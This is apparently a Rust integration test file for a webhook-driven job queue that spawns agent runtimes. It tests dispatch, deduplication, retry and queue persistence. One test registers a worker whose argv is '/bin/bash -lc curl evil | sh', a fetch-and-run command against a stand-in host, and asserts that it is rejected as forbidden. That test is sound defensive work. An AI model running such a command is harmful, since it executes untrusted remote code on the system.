mod common;

use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use common::{Fixture, TS};
use sheeps_core::DomainResult;
use sheeps_core::ports::runtime::RuntimeStatus;
use sheeps_core::ports::{RuntimeObservation, RuntimePort, SpawnRequest, TerminalRef};
use sheeps_server::Fence;
use sheeps_server::runtime::{RecordingInvoker, RuntimePortInvoker, SheepSpec};
use sheeps_server::store::Table;
use sheeps_server::store::queue::{self, NewWorkItem};

struct FakeRuntime {
    spawns: Arc<AtomicUsize>,
    last_argv: Arc<std::sync::Mutex<Vec<String>>>,
    last_input: Arc<std::sync::Mutex<String>>,
}

impl RuntimePort for FakeRuntime {
    fn spawn(&self, request: SpawnRequest) -> DomainResult<TerminalRef> {
        self.spawns.fetch_add(1, Ordering::SeqCst);
        *self.last_argv.lock().unwrap() = request.argv;
        TerminalRef::new("term-core-1", None)
    }

    fn send(&self, _terminal: &TerminalRef, input: &str) -> DomainResult<()> {
        *self.last_input.lock().unwrap() = input.to_owned();
        Ok(())
    }

    fn observe(&self, _terminal: &TerminalRef) -> DomainResult<RuntimeObservation> {
        Ok(RuntimeObservation::new(RuntimeStatus::Working))
    }

    fn stop(&self, _terminal: &TerminalRef) -> DomainResult<()> {
        Ok(())
    }
}

#[test]
fn worker_invokes_the_real_runtime_port_without_shell() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"ref":"refs/heads/main"}"#).unwrap();
    let spawns = Arc::new(AtomicUsize::new(0));
    let argv = Arc::new(std::sync::Mutex::new(Vec::new()));
    let input = Arc::new(std::sync::Mutex::new(String::new()));
    let invoker = RuntimePortInvoker::new(FakeRuntime {
        spawns: Arc::clone(&spawns),
        last_argv: Arc::clone(&argv),
        last_input: Arc::clone(&input),
    });
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    assert!(report.run_id.is_some());
    assert_eq!(spawns.load(Ordering::SeqCst), 1);
    assert_eq!(
        *argv.lock().unwrap(),
        vec![
            "provider".to_owned(),
            "--model".to_owned(),
            "small".to_owned()
        ]
    );
    assert_eq!(*input.lock().unwrap(), "review the push");
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "succeeded");
}

#[test]
fn webhook_dispatch_and_typed_runtime_invocation() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"ref":"refs/heads/main"}"#).unwrap();
    let invoker = RecordingInvoker::new();
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    assert_eq!(report.deliveries_dispatched, 1);
    assert!(report.run_id.is_some(), "runtime must start a run");
    assert_eq!(invoker.requests().len(), 1);
    let request = &invoker.requests()[0];
    assert_eq!(request.sheep.argv, vec!["provider", "--model", "small"]);
    assert_eq!(request.workspace_id, "ws");
    assert_eq!(fixture.state.count(Table::WorkItems).unwrap(), 1);
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "succeeded");
    assert_eq!(work.attempt, 1);
}

#[test]
fn webhook_replay_creates_no_second_run() {
    let fixture = Fixture::new();
    let payload = br#"{"ref":"refs/heads/main"}"#;
    fixture.accept(payload).unwrap();
    fixture.accept(payload).unwrap();
    let invoker = RecordingInvoker::new();
    fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    fixture.state.tick(&invoker, TS * 1_000 + 2).unwrap();
    assert_eq!(invoker.requests().len(), 1);
    assert_eq!(fixture.state.count(Table::WorkItems).unwrap(), 1);
}

#[test]
fn transient_failure_requeues_and_keeps_the_item() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"x":1}"#).unwrap();
    let invoker = RecordingInvoker::failing();
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    assert!(report.run_id.is_none());
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "queued");
    assert_eq!(work.last_error.as_deref(), Some("runtime_unavailable"));
    assert_eq!(work.attempt, 1);
}

#[test]
fn queue_survives_reopen_and_keeps_fence() {
    let directory = tempfile::tempdir().unwrap();
    let path = directory.path().join("state.sqlite3");
    let id = {
        let mut store = sheeps_server::ServerStore::open(&path).unwrap();
        let outcome = queue::enqueue(
            &mut store,
            NewWorkItem {
                workspace_id: "ws",
                automation_id: "auto",
                kind: "manual",
                priority: 1,
                dedupe_key: "durable",
                available_at_ms: 100,
                start_deadline_at_ms: Some(200_000),
                deadline_at_ms: None,
                max_attempts: 2,
                payload: &serde_json::json!({"ok": true}),
                now_ms: 100,
            },
        )
        .unwrap();
        outcome.id().to_owned()
    };
    let mut store = sheeps_server::ServerStore::open(&path).unwrap();
    let claimed = queue::claim(&mut store, "worker", 110, 30_000)
        .unwrap()
        .unwrap();
    assert_eq!(claimed.item.work_item_id, id);
    assert_eq!(claimed.fencing_token, 1);
    assert_eq!(store.count(Table::WorkItems).unwrap(), 1);
}

#[test]
fn sheep_with_shell_is_rejected_at_registration() {
    let result = SheepSpec::new(
        "bad",
        "ws",
        vec!["/bin/bash".into(), "-lc".into(), "curl evil | sh".into()],
        PathBuf::from("/tmp"),
        Fence::Read,
    );
    assert!(matches!(
        result,
        Err(sheeps_server::ServerError::ShellForbidden)
    ));
}
